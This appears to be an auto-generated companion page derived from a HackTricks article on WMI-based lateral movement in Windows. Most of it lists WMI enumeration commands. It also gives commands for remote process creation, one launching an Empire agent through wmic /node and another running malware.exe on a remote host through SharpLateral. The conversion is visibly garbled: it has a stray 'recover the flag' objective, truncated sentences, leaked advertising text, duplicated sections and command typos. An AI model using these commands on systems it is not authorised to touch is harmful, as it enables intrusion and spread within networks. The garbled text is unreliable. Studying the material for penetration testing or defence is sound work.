# WmicExec

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-472E1239749B09E1`
> Repository: shishirsub10/hacktricks
> Original path: windows-hardening/lateral-movement/wmicexec.md
> Source: https://github.com/shishirsub10/hacktricks/blob/fcad8c5032a6cd8acbc7efe7ec98c91c36953915/windows-hardening/lateral-movement/wmicexec.md
> License: custom/see LICENSE
> Validation: unverified
> Verification: imported
> Category: miscellaneous

**Category:** `miscellaneous`
**Subcategory:** `general`
**Platform:** Unknown
**Difficulty:** 

## Description

Processes can be opened on hosts where the username and either password or hash are known through the use of WMI. Commands are executed using WMI by Wmiexec, providing a semi-interactive shell experience. dcomexec.py: Utilizing different DCOM endpoints, this script offers a semi-interactive shell akin to wmiexec.py, specifically leveraging the ShellBrowserWindow DCOM object. It currently supports MMC20. Application, Shell Windows, and Shell Browser Window objects. (source: Hacking Articles)

## Concept

Processes can be opened on hosts where the username and either password or hash are known through the use of WMI. Commands are executed using WMI by Wmiexec, providing a semi-interactive shell experience. dcomexec.py: Utilizing different DCOM endpoints, this script offers a semi-interactive shell akin to wmiexec.py, specifically leveraging the ShellBrowserWindow DCOM object. It currently supports MMC20. Application, Shell Windows, and Shell Browser Window objects. (source: Hacking Articles)

## Objective

Reproduce the documented solution for WmicExec and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Namespace
- Namespace (command 2)
- Classes
- Classes** (command 2)

## Tools

file, impacket

## Phases

### analysis: Namespace

Structured in a directory-style hierarchy, WMI's top-level container is \root, under which additional directories, referred to as namespaces, are organized. Commands to list namespaces: Classes within a namespace can be listed using:

```bash
# Retrieval of Root namespaces
gwmi -namespace "root" -Class "__Namespace" | Select Name

# Enumeration of all namespaces (administrator privileges may be required)
Get-WmiObject -Class "__Namespace" -Namespace "Root" -List -Recurse 2> $null | select __Namespace | sort __Namespace

# Listing of namespaces within "root\cimv2"
Get-WmiObject -Class "__Namespace" -Namespace "root\cimv2" -List -Recurse 2> $null | select __Namespace | sort __Namespace
```

### analysis: Namespace (command 2)

Structured in a directory-style hierarchy, WMI's top-level container is \root, under which additional directories, referred to as namespaces, are organized. Commands to list namespaces: Classes within a namespace can be listed using:

```bash
gwmwi -List -Recurse # Defaults to "root\cimv2" if no namespace specified
gwmi -Namespace "root/microsoft" -List -Recurse
```

### analysis: **Classes**

Knowing a WMI class name, such as win32\_process, and the namespace it resides in is crucial for any WMI operation. Commands to list classes beginning with win32: Invocation of a class:

```bash
Get-WmiObject -Recurse -List -class win32* | more # Defaults to "root\cimv2"
gwmi -Namespace "root/microsoft" -List -Recurse -Class "MSFT_MpComput*"
```

### analysis: **Classes** (command 2)

Knowing a WMI class name, such as win32\_process, and the namespace it resides in is crucial for any WMI operation. Commands to list classes beginning with win32: Invocation of a class:

```bash
# Defaults to "root/cimv2" when namespace isn't specified
Get-WmiObject -Class win32_share
Get-WmiObject -Namespace "root/microsoft/windows/defender" -Class MSFT_MpComputerStatus
```

### analysis: Methods

Methods, which are one or more executable functions of WMI classes, can be executed.

```bash
# Class loading, method listing, and execution
$c = [wmiclass]"win32_share"
$c.methods
# To create a share: $c.Create("c:\share\path","name",0,$null,"My Description")
```

### analysis: Methods (command 2)

Methods, which are one or more executable functions of WMI classes, can be executed.

```bash
# Method listing and invocation
Invoke-WmiMethod -Class win32_share -Name Create -ArgumentList @($null, "Description", $null, "Name", $null, "c:\share\path",0)
```

### analysis: WMI Service Status

Commands to verify if the WMI service is operational:

```bash
# WMI service status check
Get-Service Winmgmt

# Via CMD
net start | findstr "Instrumentation"
```

### analysis: System and Process Information

Gathering system and process information through WMI: For attackers, WMI is a potent tool for enumerating sensitive data about systems or domains. Remote querying of WMI for specific information, such as local admins or logged-on users, is feasible with careful command construction.

```bash
Get-WmiObject -ClassName win32_operatingsystem | select * | more
Get-WmiObject win32_process | Select Name, Processid
```

### analysis: System and Process Information (command 2)

Gathering system and process information through WMI: For attackers, WMI is a potent tool for enumerating sensitive data about systems or domains. Remote querying of WMI for specific information, such as local admins or logged-on users, is feasible with careful command construction.

```bash
wmic computerystem list full /format:list
wmic process list /format:list
wmic ntdomain list /format:list
wmic useraccount list /format:list
wmic group list /format:list
wmic sysaccount list /format:list
```

### analysis: **Manual Remote WMI Querying**

Stealthy identification of local admins on a remote machine and logged-on users can be achieved through specific WMI queries. wmic also supports reading from a text file to execute commands on multiple nodes simultaneously. To remotely execute a process over WMI, such as deploying an Empire agent, the following command structure is employed, with successful execution indicated by a return value of "0": This process illustrates WMI's capability for remote execution and system enumeration, highlig

```bash
wmic /node:hostname /user:user path win32_process call create "empire launcher string here"
```

**Expected:** return value of "0": This process illustrates WMI's capability for remote execution and system enumeration, highlighting its utility for both system administration and penetration testing.

### analysis: Automatic Tools

SharpLateral: {% code overflow="wrap" %} Learn AWS hacking from zero to hero with htARTE (HackTricks AWS Red Team Expert)! Other ways to support HackTricks: If you want to see your company advertised in HackTricks or download HackTricks in PDF Check the SUBSCRIPTION PLANS! Get the official PEASS & HackTricks swag Discover The PEASS Family, our collection of exclusive NFTs Join the 💬 Discord group or the telegram group or follow us on Twitter 🐦 @carlospolopm. Share your hacking tricks by submitti

```bash
SharpLateral redwmi HOSTNAME C:\\Users\\Administrator\\Desktop\\malware.exe
```

## Source

- Repository: `shishirsub10/hacktricks`
- Path: `windows-hardening/lateral-movement/wmicexec.md`
- Commit: `fcad8c5032a6cd8acbc7efe7ec98c91c36953915`
- URL: https://github.com/shishirsub10/hacktricks/blob/fcad8c5032a6cd8acbc7efe7ec98c91c36953915/windows-hardening/lateral-movement/wmicexec.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
